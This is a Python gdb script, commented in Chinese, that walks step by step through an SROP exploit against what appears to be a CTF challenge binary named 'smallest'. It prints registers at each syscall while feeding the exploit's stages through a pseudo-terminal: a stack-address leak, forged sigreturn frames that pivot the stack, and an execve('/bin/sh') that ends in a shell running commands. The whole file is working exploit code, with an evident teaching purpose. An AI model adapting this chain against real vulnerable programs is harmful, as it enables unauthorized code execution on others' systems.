# 用 gdb 观察 SROP 的每一步: 每次执行到 syscall 指令时停下, 打印寄存器, 再按 exp.py 的四个阶段喂入数据。
#
# 用法 (在 srop/ 目录下):  gdb -q -batch -x trace_gdb.py ./smallest
#
# 目标程序的 stdin/stdout 接到一个伪终端 (pty) 上, 脚本往 pty 里写数据, 相当于攻击者的输入。
# 断点设在 0x4000be (syscall 指令本身), 所以每停下一次就是程序马上要执行一个系统调用。
import os
import pty
import struct
import sys
import tty
import time

import gdb

gdb.execute('set pagination off')
gdb.execute('set confirm off')

START = 0x4000b0        # xor rax,rax; mov edx,0x400; mov rsi,rsp; mov rdi,rax; syscall; ret
SYSCALL_RET = 0x4000be  # syscall; ret

# ---- 伪造 Signal Frame: 字段偏移与 pwntools 的 SigreturnFrame (amd64) 一致, 总长 304 字节 ----
FRAME_OFFSETS = dict(r8=0x28, r9=0x30, r10=0x38, r11=0x40, r12=0x48, r13=0x50, r14=0x58, r15=0x60,
                     rdi=0x68, rsi=0x70, rbp=0x78, rbx=0x80, rdx=0x88, rax=0x90, rcx=0x98,
                     rsp=0xa0, rip=0xa8, eflags=0xb0)


def sigframe(**regs):
    buf = bytearray(304)
    struct.pack_into('<Q', buf, 0xb8, 0x33)             # csgsfs: cs = 0x33 (__USER_CS), 其余为 0
    for name, value in regs.items():
        struct.pack_into('<Q', buf, FRAME_OFFSETS[name], value)
    return bytes(buf)


p64 = lambda x: struct.pack('<Q', x)


def show_regs():
    print(gdb.execute('info registers rax rdi rsi rdx rsp rip', to_string=True).strip())


def cont():
    gdb.execute('continue')


# ---- 伪终端 + 断点 ----
master, slave = pty.openpty()
tty.setraw(master)
tty.setraw(slave)
gdb.execute('set inferior-tty %s' % os.ttyname(slave))
gdb.execute('break *0x4000be')
gdb.execute('run')

print('\n[1] 第 1 次 read(0, rsp, 0x400) 之前')
show_regs()
os.write(master, p64(START) * 3)                # 阶段 1

cont()
print('\n[2] 第 2 次 read 之前 (ret 回到 start, rsp 上移了 8 字节)')
show_regs()
os.write(master, p64(START + 3)[:1])            # 阶段 2: 只发 1 个字节

cont()
print('\n[3] 跳到 0x4000b3 之后: rax = 1 (上一次 read 的返回值), 即将执行 write(1, rsp, 0x400)')
show_regs()
cont()                                          # write 执行完, ret 回到 start, 停在第 3 次 read 之前
time.sleep(0.2)
leak = os.read(master, 0x400)
stack_addr = struct.unpack_from('<Q', leak, 8)[0]
print('\n[4] 第 3 次 read 之前。write 打印出的栈上内容 (前 3 个 8 字节):',
      [hex(x) for x in struct.unpack_from('<3Q', leak, 0)], '=> 栈地址 %#x' % stack_addr)
show_regs()
os.write(master, p64(START) + b'a' * 8 + sigframe(  # 阶段 3: 伪造的 frame: read(0, stack_addr, 0x400)
    rax=0, rdi=0, rsi=stack_addr, rdx=0x400, rsp=stack_addr, rip=SYSCALL_RET))

cont()
print('\n[5] 第 4 次 read 之前 (rsp 指向 frame 前面的 8 字节占位)')
show_regs()
os.write(master, p64(SYSCALL_RET) + b'b' * 7)   # 15 字节 => rax = 15

cont()
print('\n[6] rax = 15, 即将执行 rt_sigreturn。rsp 指向伪造的 Signal Frame:')
show_regs()
print(gdb.execute('x/8gx $rsp', to_string=True).strip())
cont()
print('\n[7] sigreturn 之后: 全部寄存器变成 frame 里的值, 即将执行 read(0, 栈地址, 0x400)')
show_regs()

frame2 = p64(START) + b'b' * 8 + sigframe(rax=59, rdi=stack_addr + 0x140, rsi=0, rdx=0,   # 阶段 4: execve("/bin/sh", 0, 0)
                                         rsp=stack_addr, rip=SYSCALL_RET)
os.write(master, frame2.ljust(0x140, b'\x00') + b'/bin/sh\x00')

cont()
print('\n[8] 新栈上的第 2 次 read 之前')
show_regs()
os.write(master, p64(SYSCALL_RET) + b'b' * 7)   # 15 字节 => rax = 15

cont()
print('\n[9] 第 2 次 rt_sigreturn 之前。栈地址处的内容 (frame 紧跟在两个占位之后, 0x140 处是 "/bin/sh"):')
show_regs()
print(gdb.execute('x/8gx %#x' % stack_addr, to_string=True).strip())
print(gdb.execute('x/s %#x' % (stack_addr + 0x140), to_string=True).strip())

cont()
print('\n[10] 第 2 次 sigreturn 之后: rax = 59, 即将执行 execve("/bin/sh", 0, 0)')
show_regs()

os.write(master, b'id; whoami; echo __PWN_OK__; cat /proc/$$/cmdline | od -c | head -2; exit\n')
gdb.execute('delete breakpoints')              # execve 之后 0x4000be 处的断点已经不存在了, 先删掉
cont()                                          # execve 之后 gdb 跟着新的程序 (dash), shell 执行上面写入 pty 的命令后 exit
time.sleep(0.2)
os.close(slave)                                # 目标进程已退出, 把自己手里的 slave 也关掉, 这样读 master 不会一直阻塞
out = b''
try:
    while True:
        out += os.read(master, 4096)           # slave 全部关闭后读 master 会抛 OSError (EIO), 用它来判断读完了
except OSError:
    pass
print('\n[11] shell 里执行命令的输出:')
print(out.decode(errors='replace'))
